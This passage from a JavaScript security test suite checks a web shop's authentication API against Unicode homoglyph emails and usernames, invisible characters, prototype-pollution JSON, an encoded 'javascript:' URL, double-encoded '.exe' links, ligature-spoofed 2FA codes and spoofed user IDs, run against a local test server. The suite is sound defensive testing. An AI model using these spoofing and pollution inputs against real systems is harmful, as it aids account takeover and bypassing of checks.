          pendingVerifyOtps: {},
          pendingResetOtps: {},
          pendingDeleteOtps: {},
          pendingRegistrations: {},
          retiredEmails: {},
          botQuarantine: {},
          botStrikes: {},
          botVerifyFails: {},
          handshakes: {},
          botChallenges: {},
          botTokens: {}
        }),
        'utf8'
      );
      return dir;
    }
    
    function readJson(filePath, fallback) {
      try {
        return JSON.parse(fs.readFileSync(filePath, 'utf8'));
      } catch {
        return fallback;
      }
    }
    
    function writeJson(filePath, data) {
      fs.writeFileSync(filePath, JSON.stringify(data, null, 2), 'utf8');
    }
    
    function extractSetCookies(res) {
      if (typeof res.headers.getSetCookie === 'function') return res.headers.getSetCookie();
      const single = res.headers.get('set-cookie');
      return single ? [single] : [];
    }
    
    function cookieHeaderFromSetCookies(setCookies) {
      return setCookies
        .map(c => c.split(';')[0].trim())
        .filter(kv => kv.includes('=') && !kv.endsWith('='))
        .join('; ');
    }
    
    function hashPasswordScrypt(plain) {
      const salt = crypto.randomBytes(16).toString('hex');
      const derived = crypto.scryptSync(plain, salt, 32).toString('hex');
      return `scrypt$${salt}$${derived}`;
    }
    
    async function waitForServer(baseUrl, timeoutMs = 15000) {
      const start = Date.now();
      while (Date.now() - start < timeoutMs) {
        try {
          const r = await fetch(`${baseUrl}/api/health`);
          if (r.ok) return true;
        } catch {}
        await new Promise(r => setTimeout(r, 200));
      }
      throw new Error(`Server at ${baseUrl} did not become ready within ${timeoutMs}ms`);
    }
    
    function startServer({ port, dataDir, env = {}, useDist = false }) {
      const serverEntry = useDist && fs.existsSync(path.join(ROOT, 'dist', 'server.cjs'))
        ? [process.execPath, [path.join(ROOT, 'dist', 'server.cjs')]]
        : [path.join(ROOT, 'node_modules', '.bin', 'tsx'), [path.join(ROOT, 'server.ts')]];
    
      const proc = spawn(serverEntry[0], serverEntry[1], {
        cwd: ROOT,
        env: {
          ...process.env,
          PORT: String(port),
          SOCIALCART_DATA_DIR: dataDir,
          LIVE_TEST_BOT_SECRET: TEST_SECRET,
          SESSION_SECRET: process.env.SESSION_SECRET || crypto.randomBytes(32).toString('hex'),
          TRUST_PROXY: 'true',
          GLOBAL_RATE_LIMIT_MAX_REQUESTS: '1000',
          ...env
        },
        stdio: ['ignore', 'pipe', 'pipe']
      });
      let stderrBuf = '';
      proc.stderr.on('data', d => { stderrBuf += String(d); });
      return {
        proc,
        getStderr: () => stderrBuf,
        stop: async () => {
          if (proc.exitCode !== null) return;
          proc.kill('SIGTERM');
          await new Promise(resolve => {
            const t = setTimeout(() => {
              try { proc.kill('SIGKILL'); } catch {}
              resolve();
            }, 3000);
            proc.once('exit', () => { clearTimeout(t); resolve(); });
          });
        }
      };
    }
    
    async function apiJson(baseUrl, method, reqPath, body, headers = {}) {
      const res = await fetch(`${baseUrl}${reqPath}`, {
        method,
        headers: {
          ...(body !== undefined ? { 'Content-Type': 'application/json' } : {}),
          ...headers
        },
        body: body !== undefined ? JSON.stringify(body) : undefined,
        redirect: 'manual'
      });
      const text = await res.text();
      let json = null;
      try { json = JSON.parse(text); } catch {}
      return { status: res.status, headers: res.headers, setCookies: extractSetCookies(res), text, json };
    }
    
    async function getHandshakeAndBot(baseUrl, dataDir, extraHeaders = {}) {
      const reqHeaders = { 'User-Agent': 'UnicodeSecTest/1.0', ...extraHeaders };
      const hs = await apiJson(baseUrl, 'POST', '/api/auth/handshake', {}, reqHeaders);
      const hsToken = hs.json?.handshakeToken || '';
      let botToken = '';
      const ch = await apiJson(baseUrl, 'GET', '/api/auth/bot-challenge', undefined, reqHeaders);
      const chalId = ch.json?.challengeId || ch.json?.id || '';
      if (chalId && dataDir) {
        const state = readJson(path.join(dataDir, 'auth_security_state.json'), {});
        const ans = state?.botChallenges?.[chalId]?.answer;
        if (ans !== undefined) {
          await new Promise(r => setTimeout(r, 700));
          const vr = await apiJson(baseUrl, 'POST', '/api/auth/verify-bot-challenge', {
            challengeId: chalId,
            answer: String(ans),
            elapsedMs: 750,
            telemetry: { elapsedMs: 750, pointerMoves: 4, keystrokes: 2 }
          }, reqHeaders);
          botToken = vr.json?.botToken || '';
        }
      }
      return { hsToken, botToken, reqHeaders };
    }
    
    // =======================================================
    // LAYER 1: UNIT TESTS (pure functions via tsx)
    // =======================================================
    function runUnitTests() {
      console.log('\n=== LAYER 1: UNIT TESTS ===');
      const script = `
        import {
          validateEmailFormat,
          validateUsernameFormat,
          isDisposableEmail,
          canonicalizeEmail,
          validatePasswordStrength,
          normalizeOtpDigits
        } from './src/utils/authSecurity';
        import { validateCardHolder, scanUrlOrFile, sanitizePayload } from './src/utils/security';
    
        const out: Array<[string, boolean, string?]> = [];
        const chk = (name: string, ok: boolean, detail = '') => out.push([name, ok, detail]);
    
        // Email matrix
        const badEmails = [
          ['Turkish I', 'user@mail\\u0130nator.com'],
          ['Dotless i', 'user@mail\\u0131nator.com'],
          ['Long s', 'user@\\u017Fharklasers.com'],
          ['Kelvin TLD', 'user@site.u\\u212A'],
          ['Kelvin local', '\\u212Aarl@gmail.com'],
          ['Greek question mark U+037E', 'user\\u037E@gmail.com'],
          ['Greek varia U+1FEF', 'user\\u1FEF@gmail.com'],
          ['ZWSP', 'a@mail\\u200Binator.com'],
          ['Soft hyphen', 'a@mail\\u00ADinator.com'],
          ['RLO BiDi', 'a@ex\\u202Eample.com'],
          ['Combining dot', 'a@mail\\u0307inator.com'],
          ['Fullwidth g', 'a@\\uFF47mail.com'],
          ['Cyrillic a', 'a@gm\\u0430il.com'],
          ['Greek iota', 'a@gma\\u03B9l.com'],
          ['32x Turkish I expansion', '\\u0130'.repeat(32) + '@gmail.com'],
          ['Double dot local', 'a..b@gmail.com'],
          ['Leading dot local', '.ab@gmail.com'],
          ['Trailing dot local', 'ab.@gmail.com'],
          ['Double dot domain', 'a@b..com'],
          ['No TLD', 'a@b'],
          ['1-char TLD', 'a@b.c'],
          ['Over 128 chars', 'x'.repeat(120) + '@gmail.com'],
          ['Disposable mailinator', 'x@mailinator.com'],
          ['Disposable yopmail', 'x@yopmail.com'],
          ['Disposable tempmail', 'x@tempmail.com'],
        ];
        for (const [label, val] of badEmails) {
          chk('validateEmailFormat rejects ' + label, !validateEmailFormat(val).valid, val);
        }
        chk('validateEmailFormat accepts Gmail +tag/dots', validateEmailFormat('Ahmed.Test+1@gmail.com').valid);
        chk('validateEmailFormat accepts edu/org', validateEmailFormat('user@university.edu').valid && validateEmailFormat('name@company.org').valid);
    
        chk('isDisposableEmail detects known disposable', isDisposableEmail('x@mailinator.com') && isDisposableEmail('x@yopmail.com') && isDisposableEmail('x@tempmail.com'));
        chk('isDisposableEmail allows normal', !isDisposableEmail('x@gmail.com') && !isDisposableEmail('x@university.edu'));
        chk('isDisposableEmail returns false on non-ASCII (pre-rejected by format check)', !isDisposableEmail('user@mail\\u0130nator.com'));
    
        chk('canonicalizeEmail trims & NFC lowers', canonicalizeEmail('  Test@Example.COM ') === 'test@example.com');
        chk('canonicalizeEmail Gmail dots/+tag/googlemail', canonicalizeEmail('a.b+tag@googlemail.com') === 'ab@gmail.com' && canonicalizeEmail('A.B@GMAIL.COM') === 'ab@gmail.com');
        chk('canonicalizeEmail does not silently fold Kelvin', canonicalizeEmail('\\u212Aarl@gmail.com') !== 'karl@gmail.com');
        chk('canonicalizeEmail does not silently fold Greek U+037E to ;', !canonicalizeEmail('a\\u037Eb@gmail.com').includes(';'));
        chk('canonicalizeEmail does not silently fold Greek U+1FEF to backtick', !canonicalizeEmail('a\\u1FEFb@gmail.com').includes('\`'));
    
        // Username matrix
        const badUsers = [
          ['Kelvin', '\\u212Aelvin'],
          ['Dotless i', 'adm\\u0131n'],
          ['ZWSP', 'a\\u200Bbc'],
          ['Space', 'ab cd'],
          ['Too short', 'ab'],
          ['Too long', 'a'.repeat(26)],
          ['Leading underscore', '_abc'],
          ['Trailing underscore', 'abc_'],
          ['Leading dot', '.abc'],
          ['Double dot', 'a..b'],
          ['Double underscore', 'a__b'],
          ['Reserved user', 'user'],
          ['Reserved admin', 'admin'],
          ['Reserved prefix usr_', 'usr_test'],
          ['Reserved prefix sys_', 'sys_1'],
        ];
        for (const [label, val] of badUsers) {
          chk('validateUsernameFormat rejects ' + label, !validateUsernameFormat(val).valid, val);
        }
        chk('validateUsernameFormat accepts valid ASCII', validateUsernameFormat('Ahmad_99.ok').valid && validateUsernameFormat('user123').valid);
    
        // Fallback Google/Firebase username generator logic (matches App.tsx / AuthModal.tsx)
        const genFallback = (displayName: string, uid: string) => {
          const cleaned = displayName
            .normalize('NFKC')
            .toLowerCase()
            .replace(/\\s+/g, '_')
            .replace(/[^a-z0-9_]/g, '')
            .replace(/__+/g, '_')
            .replace(/^_+|_+$/g, '');
          return cleaned.length >= 3 && /^[a-z0-9]/.test(cleaned) && cleaned !== 'user'
            ? cleaned.slice(0, 25)
            : 'member_' + (uid.replace(/[^a-zA-Z0-9]/g, '').toLowerCase().slice(0, 8) || 'acc');
        };
        for (const sample of ['أحمد محمد', '___', 'ab', '\\u212Aelvin', 'John Doe', '   ']) {
          const generated = genFallback(sample, 'FbUid123456');
          chk('fallback username valid for ' + JSON.stringify(sample), validateUsernameFormat(generated).valid && generated !== 'user', generated);
        }
    
        // Password & card holder NFKC blocklists
        chk('validatePasswordStrength rejects fullwidth password1!', !validatePasswordStrength('\\uFF50\\uFF41\\uFF53\\uFF53\\uFF57\\uFF4F\\uFF52\\uFF441!').valid);
        chk('validatePasswordStrength rejects fullwidth username substring', !validatePasswordStrength('My\\uFF41\\uFF48\\uFF4D\\uFF41\\uFF44#99', { username: 'ahmad' }).valid);
        chk('validatePasswordStrength accepts strong password', validatePasswordStrength('Str0ng#Pass!92').valid);
        chk('validateCardHolder rejects fullwidth test', !validateCardHolder('\\uFF54\\uFF45\\uFF53\\uFF54 user').isValid);
    
        // URL/file scanner
        chk('scanUrlOrFile blocks single-encoded .exe', !scanUrlOrFile('https://example.com/a%2eexe').isSafe);
        chk('scanUrlOrFile blocks double-encoded .exe', !scanUrlOrFile('https://example.com/a%252eexe').isSafe);
        chk('scanUrlOrFile blocks double-encoded fullwidth .exe', !scanUrlOrFile('files/a%252e\\uFF45\\uFF58\\uFF45').isSafe);
        chk('scanUrlOrFile blocks fullwidth javascript:', !scanUrlOrFile('\\uFF4A\\uFF41\\uFF56\\uFF41\\uFF53\\uFF43\\uFF52\\uFF49\\uFF50\\uFF54:alert(1)').isSafe);
        chk('scanUrlOrFile blocks fullwidth double extension', !scanUrlOrFile('https://example.com/video.mp4.\\uFF45\\uFF58\\uFF45').isSafe);
        chk('scanUrlOrFile survives malformed encoding %E0%A4%A', typeof scanUrlOrFile('files/%E0%A4%A.png').isSafe === 'boolean');
        chk('scanUrlOrFile allows clean image URL', scanUrlOrFile('https://images.unsplash.com/photo-1.jpg').isSafe);
    
        // sanitizePayload prototype pollution via JSON.parse
        const pollutedInput = JSON.parse('{"__proto__":{"polluted":true},"constructor":{"a":1},"prototype":{"b":2},"ok":1}');
        const sanitized = sanitizePayload(pollutedInput);
        chk('sanitizePayload strips __proto__', !Object.prototype.hasOwnProperty.call(sanitized, '__proto__'));
        chk('sanitizePayload strips constructor & prototype', !Object.prototype.hasOwnProperty.call(sanitized, 'constructor') && !Object.prototype.hasOwnProperty.call(sanitized, 'prototype'));
        chk('sanitizePayload does not pollute Object.prototype', (Object.prototype as any).polluted !== true);
        chk('sanitizePayload preserves safe key ok', sanitized.ok === 1);
    
        // normalizeOtpDigits regression
        chk('normalizeOtpDigits Arabic/Persian/Fullwidth + ZWSP/BiDi/NBSP',
          normalizeOtpDigits('\\u200B٠١\\u202E۲۳\\u00A0４５\\uFEFF') === '012345');
    
        // base32Decode ASCII guard (same algorithm as serverAuthSecurity.ts)
        const base32Ascii = (s: string) => s.replace(/[^a-zA-Z2-7]/g, '').toUpperCase();
        chk('base32 strips ı/ſ/ß before uppercasing', base32Ascii('\\u0131\\u017F\\u00DFAB23') === 'AB23');
    
        console.log('__UNIT_JSON__' + JSON.stringify(out));
      `;
    
      const tsxBin = path.join(ROOT, 'node_modules', '.bin', 'tsx');
      const stdout = execFileSync(tsxBin, ['-e', script], { cwd: ROOT, encoding: 'utf8' });
      const marker = stdout.indexOf('__UNIT_JSON__');
      if (marker < 0) throw new Error('Failed to parse unit test output');
      const items = JSON.parse(stdout.slice(marker + '__UNIT_JSON__'.length).trim());
      items.forEach(([name, ok, detail], i) => {
        record('UNIT', `U${String(i + 1).padStart(2, '0')}`, name, ok, detail || '');
      });
    }
    
    // =======================================================
    // LAYER 2: REAL HTTP API, SPY, RESTART & PRODUCTION TESTS
    // =======================================================
    async function runApiAndSpyTests() {
      console.log('\n=== LAYER 2: REAL HTTP API & RESTART TESTS ===');
      const dataDir = createIsolatedDataDir('main');
      let srv = null;
    
      try {
        srv = startServer({ port: PORT_MAIN, dataDir, useDist: false });
        await waitForServer(BASE_URL);
    
        // Seed exact mixed-case & kelvin test users directly in isolated dataDir
        const seedPasswordPlain = 'Str0ng#Pass!99';
        const seedPasswordHash = hashPasswordScrypt(seedPasswordPlain);
        const seedUsers = [
          {
            id: 'UsrMixedCase',
            username: 'mixeduser',
            displayName: 'Mixed User',
            email: `mixed.${RUN_ID}@gmail.com`,
            password: seedPasswordHash,
            isEmailVerified: true,
            twoFactorEnabled: false,
            createdAt: new Date().toISOString()
          },
          {
            id: 'usr_kelvin_real',
            username: 'kelvin_test',
            displayName: 'Kelvin Real',
            email: `kelvin.real.${RUN_ID}@gmail.com`,
            password: seedPasswordHash,
            isEmailVerified: true,
            twoFactorEnabled: true,
            twoFactorSecret: 'JBSWY3DPEHPK3PXP',
            twoFactorBackupCodes: [hashPasswordScrypt('FF11-AA22')],
            pinHash: hashPasswordScrypt('1234'),
            createdAt: new Date().toISOString()
          },
          {
            id: 'usr_A-B',
            username: 'user_ab_upper',
            displayName: 'User AB Upper',
            email: `ab.upper.${RUN_ID}@example.com`,
            password: seedPasswordHash,
            isEmailVerified: true,
            createdAt: new Date().toISOString()
          },
          {
            id: 'usr_a.b',
            username: 'user_ab_lower',
            displayName: 'User AB Lower',
            email: `ab.lower.${RUN_ID}@example.com`,
            password: seedPasswordHash,
            isEmailVerified: true,
            createdAt: new Date().toISOString()
          }
        ];
        writeJson(path.join(dataDir, 'users.json'), seedUsers);
    
        // 2.1 Unicode email/username rejection matrix across auth endpoints
        const badEmails = [
          'user@mail\u0130nator.com',
          'user@mail\u0131nator.com',
          'user@\u017Fharklasers.com',
          'user@site.u\u212A',
          'a@mail\u200Binator.com',
          'a@mail\u00ADinator.com',
          'a@ex\u202Eample.com',
          'a@\uFF47mail.com',
          'a@gm\u0430il.com',
          '\u0130'.repeat(32) + '@gmail.com',
          'a..b@gmail.com'
        ];
        let badEmailAllRejected = true;
        let badEmailDetail = '';
        for (const em of badEmails) {
          const rReset = await apiJson(BASE_URL, 'POST', '/api/auth/send-reset-otp', { email: em });
          const rEmailOtp = await apiJson(BASE_URL, 'POST', '/api/email/send-otp', { email: em });
          const rSecAlert = await apiJson(BASE_URL, 'POST', '/api/email/security-alert', { email: em, actionType: 'card_added' });
          const rUserCreate = await apiJson(BASE_URL, 'POST', '/api/users', { username: `ok_${RUN_ID.slice(0, 6)}`, email: em, displayName: 'Test User' });
          if (rReset.status !== 400 || (rEmailOtp.status !== 400 && rEmailOtp.status !== 401) || (rSecAlert.status !== 400 && rSecAlert.status !== 401) || rUserCreate.status !== 400) {
            badEmailAllRejected = false;
            badEmailDetail = `email=${JSON.stringify(em)} statuses=${rReset.status}/${rEmailOtp.status}/${rSecAlert.status}/${rUserCreate.status}`;
            break;
          }
        }
        record('API', 'A01', 'All auth/email/users endpoints reject Unicode/invisible/dot-error emails (400/401)', badEmailAllRejected, badEmailDetail);
    
        // Reject Kelvin username on register-init & POST /api/users
        const { hsToken, botToken, reqHeaders: botReqHeaders } = await getHandshakeAndBot(BASE_URL, dataDir);
        const rRegBadUser = await apiJson(BASE_URL, 'POST', '/api/auth/register-init', {
          displayName: 'Test Kelvin',
          username: '\u212Aelvin_bad',
          email: `good.${RUN_ID}@gmail.com`,
          password: seedPasswordPlain,
          botToken
        }, { ...botReqHeaders, 'x-handshake-token': hsToken });
        const rUserBadU = await apiJson(BASE_URL, 'POST', '/api/users', {
          displayName: 'Test Kelvin',
          username: '\u212Aelvin_bad',
          email: `good2.${RUN_ID}@gmail.com`
        });
        const hsDotless = await getHandshakeAndBot(BASE_URL, dataDir, { 'X-Forwarded-For': '198.51.100.11' });
        const rRegDotless = await apiJson(BASE_URL, 'POST', '/api/auth/register-init', {
          displayName: 'Test Dotless',
          username: 'adm\u0131n',
          email: `good3.${RUN_ID}@gmail.com`,
          password: seedPasswordPlain,
          botToken: hsDotless.botToken
        }, { ...hsDotless.reqHeaders, 'x-handshake-token': hsDotless.hsToken });
        record('API', 'A02', 'register-init & POST /api/users reject Kelvin & dotless-i usernames (400)',
          rRegBadUser.status === 400 && rUserBadU.status === 400 && rRegDotless.status === 400,
          `${rRegBadUser.status}/${rUserBadU.status}/${rRegDotless.status}`);
    
        // 2.2 Gmail dot/+tag preservation vs 409 uniqueness
        const dotEmail = `dot.keep.${RUN_ID}+tag@gmail.com`;
        const rCreateDot = await apiJson(BASE_URL, 'POST', '/api/users', {
          displayName: 'Dot Keeper',
          username: `dotkeep_${RUN_ID.slice(0, 6)}`,
          email: dotEmail
        });
        const rDupAlias = await apiJson(BASE_URL, 'POST', '/api/users', {
          displayName: 'Dot Dup',
          username: `dotdup_${RUN_ID.slice(0, 6)}`,
          email: `dotkeep${RUN_ID}@googlemail.com`
        });
        const hsDup = await getHandshakeAndBot(BASE_URL, dataDir, { 'X-Forwarded-For': '198.51.100.12' });
        const rRegInitDup = await apiJson(BASE_URL, 'POST', '/api/auth/register-init', {
          displayName: 'Dot Dup Init',
          username: `dotdup2_${RUN_ID.slice(0, 5)}`,
          email: `DOTKEEP${RUN_ID}@googlemail.com`,
          password: seedPasswordPlain,
          botToken: hsDup.botToken
        }, { ...hsDup.reqHeaders, 'x-handshake-token': hsDup.hsToken });
        record('API', 'A03', 'Gmail dots/+tag preserved on stored email & googlemail alias rejected (409) in /api/users and register-init',
          rCreateDot.status === 201 && rCreateDot.json?.email === dotEmail && rDupAlias.status === 409 && rRegInitDup.status === 409,
          `create=${rCreateDot.status}(${rCreateDot.json?.email}) dup=${rDupAlias.status} regInitDup=${rRegInitDup.status}`);
    
        // 2.3 Email cooldowns (Gmail alias + actionType casing) + auth enforcement
        const coolUnauth = await apiJson(BASE_URL, 'POST', '/api/email/send-otp', { email: `cool.one.${RUN_ID}@gmail.com` });
        const secUnauth = await apiJson(BASE_URL, 'POST', '/api/email/security-alert', { email: `sec.cool.${RUN_ID}@gmail.com`, actionType: 'card_change_requested' });
        // Seed paired Gmail alias accounts (same canonical Gmail inbox, different exact user records)
        const coolEmailA = `cool.one.${RUN_ID}@gmail.com`;
        const coolEmailB = `coolone${RUN_ID}+x@googlemail.com`;
        const secEmailA = `sec.cool.${RUN_ID}@gmail.com`;
        const secEmailB = `SECCOOL${RUN_ID}@googlemail.com`;
        const extraSeedUsers = [
          { id: 'usr_cool_a', username: 'cool_a_user', displayName: 'Cool A', email: coolEmailA, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() },
          { id: 'usr_cool_b', username: 'cool_b_user', displayName: 'Cool B', email: coolEmailB, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() },
          { id: 'usr_sec_a', username: 'sec_a_user', displayName: 'Sec A', email: secEmailA, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() },
          { id: 'usr_sec_b', username: 'sec_b_user', displayName: 'Sec B', email: secEmailB, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() },
          { id: 'usr_AbC', username: 'cart_upper', displayName: 'Cart Upper', email: `cart.upper.${RUN_ID}@example.com`, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() },
          { id: 'usr_abc', username: 'cart_lower', displayName: 'Cart Lower', email: `cart.lower.${RUN_ID}@example.com`, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() },
          { id: 'usr_\u212A', username: 'cart_kelvin', displayName: 'Cart Kelvin', email: `cart.kelvin.${RUN_ID}@example.com`, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() },
          { id: 'usr_k', username: 'cart_ascii_k', displayName: 'Cart ASCII K', email: `cart.asciik.${RUN_ID}@example.com`, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() }
        ];
        writeJson(path.join(dataDir, 'users.json'), [...readJson(path.join(dataDir, 'users.json'), []), ...extraSeedUsers]);
    
        const loginAs = async (identifier) => {
          const r = await apiJson(BASE_URL, 'POST', '/api/auth/login', { identifier, password: seedPasswordPlain });
          return cookieHeaderFromSetCookies(r.setCookies);
        };
        const coolCookieA = await loginAs(coolEmailA);
        const coolCookieB = await loginAs(coolEmailB);
        const cool1 = await apiJson(BASE_URL, 'POST', '/api/email/send-otp', {}, { Cookie: coolCookieA });
        const cool2 = await apiJson(BASE_URL, 'POST', '/api/email/send-otp', {}, { Cookie: coolCookieB });
        record('API', 'A04', '/api/email/send-otp requires auth (401) & shares cooldown across Gmail dots/+tag/googlemail (429)',
          coolUnauth.status === 401 && cool1.status === 200 && cool2.status === 429,
          `unauth=${coolUnauth.status} c1=${cool1.status} c2=${cool2.status}`);
    
        const secCookieA = await loginAs(secEmailA);
        const secCookieB = await loginAs(secEmailB);
        const sec1 = await apiJson(BASE_URL, 'POST', '/api/email/security-alert', {
          actionType: 'card_change_requested',
          otpCode: '123456'
        }, { Cookie: secCookieA });
        const sec2 = await apiJson(BASE_URL, 'POST', '/api/email/security-alert', {
          actionType: 'CARD_CHANGE_REQUESTED',
          otpCode: '654321'
        }, { Cookie: secCookieB });
        record('API', 'A05', '/api/email/security-alert requires auth (401) & normalizes actionType & email for cooldown (429)',
          secUnauth.status === 401 && sec1.status === 200 && sec2.status === 429,
          `unauth=${secUnauth.status} s1=${sec1.status} s2=${sec2.status}`);
    
        // 2.4 Cart case-sensitivity, spoofed userId ignore & unauthenticated rejection
        const gGuest = await apiJson(BASE_URL, 'GET', '/api/cart?userId=GUEST');
        const pGuest = await apiJson(BASE_URL, 'POST', '/api/cart', { userId: 'GUEST', items: [{ product: { id: 'pX' }, quantity: 1 }] });
        const cookieUpper = await loginAs(`cart.upper.${RUN_ID}@example.com`);
        const cookieLower = await loginAs(`cart.lower.${RUN_ID}@example.com`);
        const cookieKelvin = await loginAs(`cart.kelvin.${RUN_ID}@example.com`);
        const cookieAsciiK = await loginAs(`cart.asciik.${RUN_ID}@example.com`);
    
        const cA = await apiJson(BASE_URL, 'POST', '/api/cart', { userId: 'usr_abc', items: [{ product: { id: 'pA' }, quantity: 1 }] }, { Cookie: cookieUpper });
        const cB = await apiJson(BASE_URL, 'POST', '/api/cart', { userId: 'usr_AbC', items: [{ product: { id: 'pB' }, quantity: 1 }] }, { Cookie: cookieLower });
        const cK = await apiJson(BASE_URL, 'POST', '/api/cart', { userId: 'usr_k', items: [{ product: { id: 'pK' }, quantity: 1 }] }, { Cookie: cookieKelvin });
        const gA = await apiJson(BASE_URL, 'GET', '/api/cart?userId=usr_abc', undefined, { Cookie: cookieUpper });
        const gB = await apiJson(BASE_URL, 'GET', '/api/cart?userId=usr_AbC', undefined, { Cookie: cookieLower });
        const gk = await apiJson(BASE_URL, 'GET', '/api/cart?userId=usr_\u212A', undefined, { Cookie: cookieAsciiK });
        record('API', 'A06', '/api/cart requires auth (401), ignores spoofed userId, preserves case & Kelvin separation',
          gGuest.status === 401 && pGuest.status === 401 &&
          cA.status === 200 && cB.status === 200 && cK.status === 200 &&
          gA.json?.[0]?.product?.id === 'pA' && gB.json?.[0]?.product?.id === 'pB' &&
          Array.isArray(gk.json) && gk.json.length === 0,
          `guest=${gGuest.status}/${pGuest.status} gA=${gA.text} gB=${gB.text} gk=${gk.text}`);
    
        // 2.5 Non-folding identifier lookups & malformed URI
        const resMixOk = await apiJson(BASE_URL, 'GET', '/api/auth/resolve-identifier?identifier=UsrMixedCase');
        const resMixLow = await apiJson(BASE_URL, 'GET', '/api/auth/resolve-identifier?identifier=usrmixedcase');
        const resKelOk = await apiJson(BASE_URL, 'GET', '/api/auth/resolve-identifier?identifier=kelvin_test');
        const resKelUni = await apiJson(BASE_URL, 'GET', `/api/auth/resolve-identifier?identifier=${encodeURIComponent('\u212Aelvin_test')}`);
        const usrKelUni = await apiJson(BASE_URL, 'GET', `/api/users/${encodeURIComponent('\u212Aelvin_test')}`);
        const usrBadUri = await apiJson(BASE_URL, 'GET', '/api/users/%E0%A4%A');
        const loginKel = await apiJson(BASE_URL, 'POST', '/api/auth/login', { identifier: '\u212Aelvin_test', password: seedPasswordPlain });
        const hs2 = await getHandshakeAndBot(BASE_URL, dataDir, { 'X-Forwarded-For': '198.51.100.13' });
        const chkKel = await apiJson(BASE_URL, 'GET', `/api/auth/check-availability?username=${encodeURIComponent('\u212Aelvin_test')}`, undefined, { ...hs2.reqHeaders, 'x-handshake-token': hs2.hsToken });
    
        record('API', 'A07', 'resolve-identifier keeps exact case on u.id', resMixOk.status === 200 && resMixLow.status === 404, `${resMixOk.status}/${resMixLow.status}`);
        record('API', 'A08', 'Kelvin does NOT fold in resolve-identifier, users/:id, login, or check-availability',
          resKelOk.status === 200 && resKelUni.status === 404 && usrKelUni.status === 404 && loginKel.status === 401 && chkKel.json?.usernameTaken === false,
          `res=${resKelOk.status}/${resKelUni.status} usr=${usrKelUni.status} login=${loginKel.status} chk=${JSON.stringify(chkKel.json)}`);
        record('API', 'A09', 'Malformed URI on GET /api/users/%E0%A4%A returns 400 (no crash)', usrBadUri.status === 400, `status=${usrBadUri.status}`);
    
        // 2.6 Login with 2FA backup code ligature ﬀ vs real FF + Step-Up Unicode action rejection
        const ligLogin = await apiJson(BASE_URL, 'POST', '/api/auth/login', {
          identifier: 'kelvin_test',
          password: seedPasswordPlain,
          totpCode: '\uFB0011-AA22'
        });
        const realLogin = await apiJson(BASE_URL, 'POST', '/api/auth/login', {
          identifier: 'kelvin_test',
          password: seedPasswordPlain,
          totpCode: 'FF11-AA22'
        });
        const kelvinCookie = cookieHeaderFromSetCookies(realLogin.setCookies);
        record('API', 'A10', 'Backup code rejects ligature ﬀ without consuming valid FF code',
          ligLogin.status === 401 && realLogin.status === 200 && Boolean(kelvinCookie),
          `lig=${ligLogin.status} real=${realLogin.status}`);
    
        const badStepUpActions = ['UPDATE_PROF\u0131LE', 'CHANGE_PA\u017FSWORD', 'CHANGE_PA\u00DFWORD', 'UPDATE_PRO\uFB01LE'];
        const stepStatuses = [];
        for (const act of badStepUpActions) {
          const sr = await apiJson(BASE_URL, 'POST', '/api/auth/verify-step-up', { action: act, pinCode: '1234' }, { Cookie: kelvinCookie });
          stepStatuses.push(sr.status);
        }
        const validStep = await apiJson(BASE_URL, 'POST', '/api/auth/verify-step-up', { action: 'UPDATE_PROFILE', pinCode: '1234' }, { Cookie: kelvinCookie });
        const badConsume = await apiJson(BASE_URL, 'POST', '/api/auth/consume-step-up', {
          stepUpToken: validStep.json?.stepUpToken,
          action: 'UPDATE_PROF\u0131LE'
        }, { Cookie: kelvinCookie });
        const okConsume = await apiJson(BASE_URL, 'POST', '/api/auth/consume-step-up', {
          stepUpToken: validStep.json?.stepUpToken,
          action: 'UPDATE_PROFILE'
        }, { Cookie: kelvinCookie });
        record('API', 'A11', 'Step-up verify & consume reject Unicode actions (400/403) and allow valid ASCII',
          stepStatuses.every(s => s === 400) && validStep.status === 200 && badConsume.status === 403 && okConsume.status === 200,
          `verifyBad=${JSON.stringify(stepStatuses)} valid=${validStep.status} badConsume=${badConsume.status} okConsume=${okConsume.status}`);
    
        // 2.7 Account deletion: carts.json collision guard + cooldown clear + revokedDeletedUserIds across restart
        const abEmail = `ab.upper.${RUN_ID}@example.com`;
        const abLowEmail = `ab.lower.${RUN_ID}@example.com`;
        const abLogin = await apiJson(BASE_URL, 'POST', '/api/auth/login', { identifier: abEmail, password: seedPasswordPlain });
        const abCookie = cookieHeaderFromSetCookies(abLogin.setCookies);
        const abLowLogin = await apiJson(BASE_URL, 'POST', '/api/auth/login', { identifier: abLowEmail, password: seedPasswordPlain });
        const abLowCookie = cookieHeaderFromSetCookies(abLowLogin.setCookies);
        await apiJson(BASE_URL, 'POST', '/api/cart', { items: [{ product: { id: 'pAB_del' }, quantity: 1 }] }, { Cookie: abCookie });
        await apiJson(BASE_URL, 'POST', '/api/cart', { items: [{ product: { id: 'pAB_keep' }, quantity: 1 }] }, { Cookie: abLowCookie });
        await apiJson(BASE_URL, 'POST', '/api/email/send-otp', {}, { Cookie: abCookie });
        await apiJson(BASE_URL, 'POST', '/api/email/security-alert', { actionType: 'card_change_requested', otpCode: '112233' }, { Cookie: abCookie });
        // Reject Unicode/invisible/dot-error emails on change-email & delete-account OTP endpoints + Kelvin/dotless-i update on POST /api/users
        const chgBad1 = await apiJson(BASE_URL, 'POST', '/api/auth/change-email/request-otp', { userId: 'usr_A-B', newEmail: 'user@mail\u0130nator.com', password: seedPasswordPlain }, { Cookie: abCookie });
        const chgBad2 = await apiJson(BASE_URL, 'POST', '/api/auth/change-email/request-otp', { userId: 'usr_A-B', newEmail: 'a..b@gmail.com', password: seedPasswordPlain }, { Cookie: abCookie });
        const delBadEm = await apiJson(BASE_URL, 'POST', '/api/auth/delete-account/request-otp', { email: 'a@mail\u200Binator.com', password: seedPasswordPlain }, { Cookie: abCookie });
        const updBadKel = await apiJson(BASE_URL, 'POST', '/api/users', { id: 'usr_A-B', username: '\u212Aelvin_upd' }, { Cookie: abCookie });
